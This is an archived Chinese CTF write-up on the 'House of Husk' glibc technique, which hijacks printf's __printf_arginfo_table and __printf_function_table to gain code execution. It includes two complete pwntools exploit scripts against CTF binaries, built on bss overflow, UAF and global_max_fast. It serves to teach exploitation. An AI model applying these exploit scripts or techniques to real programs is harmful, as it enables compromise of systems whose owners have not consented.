---
title: House-of-husk学习
author: niyah
blog_name: -NIYAH-
blog_url: http://niyah.cn/
source_url: http://niyah.cn/CTF/House-of-husk%E5%AD%A6%E4%B9%A0
published_at: '2022-01-25'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- PWN
- 格式化字符串
- BUUCTF
- C语言
- DASCTF
- Das
- IDA
- IO_FILE
- LLVM
- PWNHUB
- UAF
summary: 新姿势 参考链接：高 Glibc 版本下的堆骚操作解析 利用了 printf 的一个调用链 parseonespecmb 函数会调用 printfarginfotable 和printffunctiontable 两个函数指针中对应
  spec 索引的函数指针 printfarginfosizefunction 即调用...
license: 版权归原作者所有
content_hash: sha256:60249210f99f15027bed1e6ee8924c405ad97ff29b50e84a8859bfb42c2643f3
---

> **原文标题**：House-of-husk学习
> **作者 / 博客**：niyah（[-NIYAH-](http://niyah.cn/)）
> **原文链接**：<http://niyah.cn/CTF/House-of-husk%E5%AD%A6%E4%B9%A0>
> **发布日期**：2022-01-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

新姿势

# [#](#house-of-husk学习) House-of-husk 学习

## [#](#利用原理) 利用原理

参考链接：[高 Glibc 版本下的堆骚操作解析](https://mp.weixin.qq.com/s?__biz=MjM5NTc2MDYxMw==&mid=2458392560&idx=1&sn=73533c60d701ad5816545520bc889135&chksm=b18f277a86f8ae6ce880fd532b70bbbb70180859299f7476bd1d3033a43ea7e0b3fb6709c460&mpshare=1&scene=23&srcid=0916yGLvaaM3pZ9PY81C5D8W&sharer_sharetime=1631793106745&sharer_shareid=a934676a75a04c6ea85c1e3e4f6123af#rd)

利用了 `printf` 的一个调用链

```c
printf->vfprintf->printf_positional->__parse_one_specmb->__printf_arginfo_table(spec)
```

_parse_one_specmb 函数会调用 __printf_arginfo_table 和__printf_function_table 两个函数指针中对应 spec 索引的函数指针 printf_arginfo_size_function

> 这个 spec 索引指针就是格式化字符的 ascii 码值，比如 printf ("% s")，那么就是 s 的 ascii 码值。

即调用 (__printf_arginfo_table+'spec’8) 和 (printf_function_table+'spec’8) 这两个函数指针。

实际情况会先调用__printf_arginfo_table 中对应的 spec 索引的函数指针

## [#](#利用条件) 利用条件

调用的前提便是__printf_arginfo_table 和__printf_function_table 均不为 0，当然大前提是程序要有 printf 和格式化字符串参数

> - __printf_function_table != 0
> - __printf_arginfo_table = heap_addr
> - heap_addr+‘spec’*8 = one_gadget
>
> **其中 heap_addr 可以为任何可控地址**

如果我们可以将可控的地址写到 __printf_arginfo_table 和 __printf_function_table 便可以进行利用，如 large bin attack 写入堆地址

## [#](#例题) 例题

### [#](#readme_revenge) readme_revenge

首先是对 name 进行输入，其中 name 存在于 bss 段

![image-20220126185959019](./images/01.webp)

那么我们可以直接从 bss 段溢出覆盖各种我们需要的条件

```python
# -*- encoding: utf-8 -*-
import sys
import os
import requests
from pwn import *
binary = './readme_revenge'
os.system('chmod +x %s'%binary)
context.binary = binary
context.log_level = 'debug'
elf = ELF(binary)
libc = elf.libc
# libc = ELF('')
DEBUG = 1
if DEBUG:
    libc = elf.libc
    p = process(binary)
    # p = process(['qemu-arm', binary])
    # p = process(['qemu-arm', binary,'-g','1234'])
    # p = process(['qemu-aarch64','-L','','-g','1234',binary])
else:
    host = ''
    port = ''
    p = remote(host,port)

l64 = lambda            : ras(u64(p.recvuntil('\x7f')[-6:].ljust(8,'\x00')))
l32 = lambda            : ras(u32(p.recvuntil('\xf7')[-4:].ljust(4,'\x00')))
uu64= lambda a          : ras(u64(p.recv(a).ljust(8,'\x00')))
uu32= lambda a          : ras(u32(p.recv(a).ljust(4,'\x00')))
sla = lambda a,b        : p.sendlineafter(str(a),str(b))
sa  = lambda a,b        : p.sendafter(str(a),str(b))
lg  = lambda name,data  : p.success(name + ': \033[1;36m 0x%x \033[0m' % data)
se  = lambda payload    : p.send(payload)
rl  = lambda            : p.recv()
sl  = lambda payload    : p.sendline(payload)
ru  = lambda a          : p.recvuntil(str(a))
rint= lambda x = 12     : int( p.recv(x) , 16)

def ras( data ):
    lg('leak' , data)
    return data

def dbg( b = null):
    if (b == null):
        gdb.attach(p)
        pause()
    else:
        gdb.attach(p,'b %s'%b)

def cmd(num):
    sla('>',num)

def attack():

    flag_addr = 0x00000000006B4040
    name_addr = 0x00000000006B73E0
    argv_addr = 0x00000000006b7980

    __printf_function_table_addr = 0x00000000006B7A28
    __printf_arginfo_table_addr = 0x00000000006B7AA8
    # 由于是静态连接，这两个地址可以自己去 printf 函数中去找

    stack_chk_fail = 0x00000000004359b0

    payload  = p64(flag_addr)
    payload  = payload.ljust(0x73*8 , '\x00')
    payload += p64(stack_chk_fail) #设置要执行的函数
    payload  = payload.ljust(argv_addr - name_addr , '\x00')
    payload += p64( name_addr ) #设置 argv[0] 即程序名地址为 flag 的地址、
    payload  = payload.ljust(__printf_function_table_addr - name_addr , '\x00')
    payload += p64(1)
    payload  = payload.ljust(__printf_arginfo_table_addr - name_addr , '\x00')
    payload += p64( name_addr ) #设置要执行的函数地址 （需要算好偏移）

    # 本题输入在bss段，可以将下面的东西全部覆盖到
    sl(payload)

    # p.success(getShell())
    p.interactive()

attack()

'''
@File    :   readme_revenge.py
@Time    :   2022/01/26 18:11:40
@Author  :   Niyah
'''
```

### [#](#送分题) 送分题

本题逻辑很清晰，且可以申请两个特别大的块，并且有个 uaf 可以对 unsorted bin 进行修改，我们泄露出 libc 地址后直接攻击 global_max_fast 让特别大的块也属于 fast bin 随后释放两个大块的时候就会把这两个大块的地址写到 main_arena 附近，如果我们控制好堆块大小，可以直接写到 __printf_arginfo_table 和 __printf_function_table

此时让__printf_arginfo_table 处指向的这个堆块的合适位置为一个函数指针，便可以在 printf 的时候调用这个函数从而 getshell

![1](./images/02.webp)

```python
# -*- encoding: utf-8 -*-
import sys
import os
import requests
from pwn import *
binary = './sftpwn'
os.system('chmod +x %s'%binary)
context.binary = binary
context.log_level = 'debug'
elf = ELF(binary)
libc = elf.libc
# libc = ELF('')
DEBUG = 1
if DEBUG:
    libc = elf.libc
    p = process(binary)

else:
    host = ''
    port = ''
    p = remote(host,port)

l64 = lambda            : ras(u64(p.recvuntil('\x7f')[-6:].ljust(8,'\x00')))
l32 = lambda            : ras(u32(p.recvuntil('\xf7')[-4:].ljust(4,'\x00')))
uu64= lambda a          : ras(u64(p.recv(a).ljust(8,'\x00')))
uu32= lambda a          : ras(u32(p.recv(a).ljust(4,'\x00')))
sla = lambda a,b        : p.sendlineafter(str(a),str(b))
sa  = lambda a,b        : p.sendafter(str(a),str(b))
lg  = lambda name,data  : p.success(name + ': \033[1;36m 0x%x \033[0m' % data)
se  = lambda payload    : p.send(payload)
rl  = lambda            : p.recv()
sl  = lambda payload    : p.sendline(payload)
ru  = lambda a          : p.recvuntil(str(a))
rint= lambda x = 12     : int( p.recv(x) , 16)

def ras( data ):
    lg('leak' , data)
    return data

def dbg( b = null):
    if (b == null):
        gdb.attach(p)
        pause()
    else:
        gdb.attach(p,'b %s'%b)

def cmd(num):
    sla('>',num)

def attack():

    __printf_arginfo_table = 0x3ec870
    __printf_function_table = 0x3f0658
    main_arena = libc.sym['__malloc_hook']-0x10

    size1 = (__printf_arginfo_table - main_arena)*2 - 0x50
    size2 = (__printf_function_table - main_arena)*2 - 0x50
    # 算好 size ，让其 free 时刚好在 __printf_arginfo_table 和 __printf_function_table
    lg('size1',size1)
    lg('size2',size2)

    sla('big box, what size?' , size1)
    sla('bigger box, what size?' , size2)
    sla('rename?(y/n)' , 'y')

    __malloc_hook = l64() - 0x70
    libc.address = __malloc_hook - libc.sym['__malloc_hook']
    global_max_fast = libc.address + 0x3ed940
    ogg = libc.address + 0x10a45c

    lg('global_max_fast',global_max_fast)
    lg('ogg',ogg)

    sla('name' , flat(global_max_fast - 0x10 , global_max_fast - 0x10))
    sla('(1:big/2:bigger)' , 1)

    payload = 'a'*8*(0x73-2) + p64(ogg)*2
    # q：为什么要 -2 ？
    # a：因为堆块头部包含了 0x10 大小

    # dbg()
    sla(':' , payload)

    # p.success(getShell())
    p.interactive()

attack()

'''
@File    :   sftpwn-wp.py
@Time    :   2022/01/26 16:20:33
@Author  :   Niyah
'''
```
